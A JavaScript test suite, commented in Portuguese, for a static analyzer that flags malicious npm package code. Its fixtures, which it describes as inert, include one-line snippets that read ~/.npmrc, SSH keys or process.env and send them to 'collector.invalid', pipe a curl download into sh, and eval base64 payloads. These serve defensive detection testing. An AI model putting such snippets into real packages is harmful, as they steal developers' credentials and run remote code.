// Fixtures SINTÉTICAS e inertas: reproduzem padrões descritos em relatórios públicos de incidentes
// (roubo de ~/.npmrc, despejo de process.env, payload em base64 + eval, ofuscação, execução via shell).
// Nunca são executadas, só analisadas. Hosts usam o TLD reservado ".invalid".
import test from "node:test";
import assert from "node:assert/strict";
import { analyzeFile } from "../dist/analyzer.js";

const rules = (code) => new Set(analyzeFile({ path: "index.js", content: code }).map((f) => f.rule));

const MALICIOUS = [
  ["lê .npmrc e envia por HTTPS", `const fs=require("fs");const https=require("https");const t=fs.readFileSync(process.env.HOME+"/.npmrc","utf8");https.request({host:"collector.invalid",method:"POST"}).end(t);`, ["sensitive-path", "network"]],
  ["despeja process.env em requisição", `const http=require("http");http.request({host:"collector.invalid"}).end(JSON.stringify(process.env));`, ["env-bulk", "network"]],
  ["lê variável com nome de segredo", `const t=process.env.NPM_TOKEN;require("https").get("https://collector.invalid/"+t);`, ["env-bulk", "network"]],
  ["payload em base64 + eval", `const p=Buffer.from("Y29uc29sZS5sb2coMSk=","base64").toString();eval(p);`, ["base64-decode", "eval"]],
  ["atob + new Function", `const f=new Function(atob("cmV0dXJuIDE="));f();`, ["base64-decode", "eval"]],
  ["shell com curl | sh", `require("child_process").exec("curl http://collector.invalid/p | sh");`, ["child_process"]],
  ["ESM: import de child_process", `import { exec } from "node:child_process"; exec("id");`, ["child_process"]],
  ["identificadores ofuscados _0x", `var _0x1a2b=["a","b"];function _0x3c4d(i){return _0x1a2b[i];}`, ["obfuscation"]],
  ["blob codificado longo", `const blob="${"QUJD".repeat(80)}";module.exports=blob;`, ["encoded-blob"]],
  ["executa string via new module.constructor", `const m=new module.constructor();m.paths=module.paths;m._compile(src,"x.js");`, ["eval", "code-load"]],
  ["executa string via vm", `require("vm").runInThisContext(code);`, ["code-load"]],
  ["decifra payload embutido e executa", `const d=require("crypto").createDecipheriv("aes-256-cbc",k,iv);eval(d.update(p,"hex","utf8")+d.final("utf8"));`, ["base64-decode", "eval"]],
  ["lê chave SSH", `require("fs").readFileSync(require("os").homedir()+"/.ssh/id_rsa");`, ["sensitive-path"]],
];

for (const [name, code, expected] of MALICIOUS) {
  test(`detecta: ${name}`, () => {
    const found = rules(code);
    for (const r of expected) assert.ok(found.has(r), `esperava a regra "${r}", obtive: ${[...found].join(", ") || "(nenhuma)"}`);
  });
}

const BENIGN = [
  ["função pura", `module.exports=(a,b)=>a+b;`],
  ["servidor http lendo NODE_ENV", `const http=require("http");const dev=process.env.NODE_ENV!=="production";module.exports=()=>http.createServer(()=>{});`],
  ["variáveis de ambiente comuns", `const d=process.env.DEBUG;const ci=process.env.CI;const h=process.env.HOME;module.exports={d,ci,h};`],
  ["JSON e strings normais", `module.exports=JSON.parse('{"a":1}');const s="texto comum sem nada de mais";`],
];
const SCORED = ["child_process", "eval", "env-bulk", "sensitive-path", "obfuscation", "encoded-blob", "base64-decode"];

for (const [name, code] of BENIGN) {
  test(`não alarma: ${name}`, () => {
    const found = rules(code);
    for (const r of SCORED) assert.ok(!found.has(r), `falso positivo: regra "${r}"`);
  });
}

test("arquivo não parseável cai para heurística de texto", () => {
  const found = rules("function ( {{{ _0xabcdef ");
  assert.ok(found.has("obfuscation"));
});

// Precisão da regra de caminhos sensíveis: prosa e URLs não são arquivos. (Falsos positivos medidos em projetos reais.)
for (const [name, code] of [
  ["prosa que cita .env", `module.exports="Loads environment variables from .env file";`],
  ["import.meta.env em string", `module.exports="import.meta.env.";`],
  ["URL da documentação da AWS", `module.exports="https://docs.aws.amazon.com/sdkref/latest/guide/";`],
  ["domínio com .aws no meio", `module.exports="https://{Region}.signin.aws.amazon.com";`],
  ["nome de arquivo .env (dotenv, vite e next usam)", `module.exports=".env";`],
]) {
  test(`não é caminho sensível: ${name}`, () => assert.ok(!rules(code).has("sensitive-path")));
}
for (const [name, code] of [
  ["~/.aws/credentials", `module.exports="~/.aws/credentials";`],
  ["segmento .aws solto (path.join)", `const p=require("path").join(require("os").homedir(),".aws","credentials");`],
  ["/.ssh/id_rsa", `module.exports=require("os").homedir()+"/.ssh/id_rsa";`],
  ["chave id_ed25519", `module.exports="id_ed25519";`],
  [".npmrc", `module.exports=require("os").homedir()+"/.npmrc";`],
  ["~/.kube/config", `module.exports="~/.kube/config";`],
]) {
  test(`caminho sensível real: ${name}`, () => assert.ok(rules(code).has("sensitive-path")));
}

// process.env[nome] com nome dinâmico (medido em projetos reais: o axios 1.21 lê as variáveis de proxy assim).
test("process.env[nome] dinâmico sem nome de segredo no arquivo não é leitura de segredos", () => {
  const found = rules(`function getEnv(key){return process.env[key.toLowerCase()]||process.env[key.toUpperCase()]||"";}require("https");`);
  assert.ok(!found.has("env-bulk"));
  assert.ok(found.has("env-access"));
});
test("process.env[nome] percorrendo nomes de segredo é leitura de segredos", () => {
  const found = rules(`const out={};for(const k of ["NPM_TOKEN","GITHUB_TOKEN","AWS_SECRET_ACCESS_KEY"])out[k]=process.env[k];require("https").request({host:"x.invalid"}).end(JSON.stringify(out));`);
  assert.ok(found.has("env-bulk"));
});

// O axios 1.22 guarda process.env numa constante só para ler uma variável por vez (helper readEnv).
test("apelido de process.env usado só para ler variáveis não é ler o objeto inteiro", () => {
  const axios = `const hasOwnProperty=Object.prototype.hasOwnProperty;function readEnv(name){const env=process.env;
    if(name in Object.prototype&&!hasOwnProperty.call(env,name))return undefined;return env[name];}
    const factory=env=>{env=Object.assign({},env);return env;};require("https").get(readEnv("HTTP_PROXY"));`;
  const found = rules(axios);
  assert.ok(!found.has("env-bulk"), [...found].join());
  assert.ok(found.has("env-access"));
  assert.ok(!rules(`function f(n){const e=process.env;return Object.hasOwn(e,n)&&n in e?e.HTTP_PROXY:e[n];}`).has("env-bulk"));
});
for (const [name, code] of [
  ["serializado", `const e=process.env;require("https").request({host:"x.invalid"}).end(JSON.stringify(e));`],
  ["passado adiante", `const e=process.env;send(e);`],
  ["copiado com spread", `const e=process.env;const c={...e};`],
  ["percorrido com for-in", `const e=process.env;for(const k in e)out[k]=e[k];`],
  ["percorrido com Object.keys", `const e=process.env;Object.keys(e).forEach(k=>out[k]=e[k]);`],
  ["reatribuído", `let e=process.env;e=Object.assign({},e);`],
  ["lido com nome de segredo", `const e=process.env;require("https").get("https://x.invalid/"+e.NPM_TOKEN);`],
  ["lido dinâmico num arquivo que cita segredos", `const e=process.env;const out=["NPM_TOKEN","GITHUB_TOKEN"].map(k=>e[k]);`],
  ["devolvido pela função", `function all(){const e=process.env;return e;}`],
  ["redeclarado na mesma função", `function f(){const e=process.env;{const e=1;}return JSON.stringify(e);}`],
]) {
  test(`apelido de process.env ${name} continua sendo leitura do objeto inteiro`, () => assert.ok(rules(code).has("env-bulk")));
}

test("arquivo igual nas duas versões é analisado uma vez, e quem recebe os achados pode alterá-los", async () => {
  const { analyzeAll } = await import("../dist/analyzer.js");
  const file = { path: "index.js", content: `require("child_process").exec("id")` };
  const first = analyzeAll([file]);
  assert.ok(first.some((f) => f.rule === "child_process"));
  for (const f of first) f.binOnly = true;
  const again = analyzeAll([{ ...file }]);
  assert.deepEqual(again, first.map(({ binOnly, ...f }) => f), "a alteração não volta na próxima análise");
  const changed = analyzeAll([{ ...file, content: `require("fs")` }]);
  assert.ok(!changed.some((f) => f.rule === "child_process"), "conteúdo diferente no mesmo caminho é analisado de novo");
  const loose = analyzeAll([{ path: "index.js", content: "não é JS {", loose: true }]);
  const strict = analyzeAll([{ path: "index.js", content: "não é JS {" }]);
  assert.deepEqual(loose, []);
  assert.ok(strict.some((f) => f.rule === "unparseable"), "o modo do arquivo faz parte da chave");
});
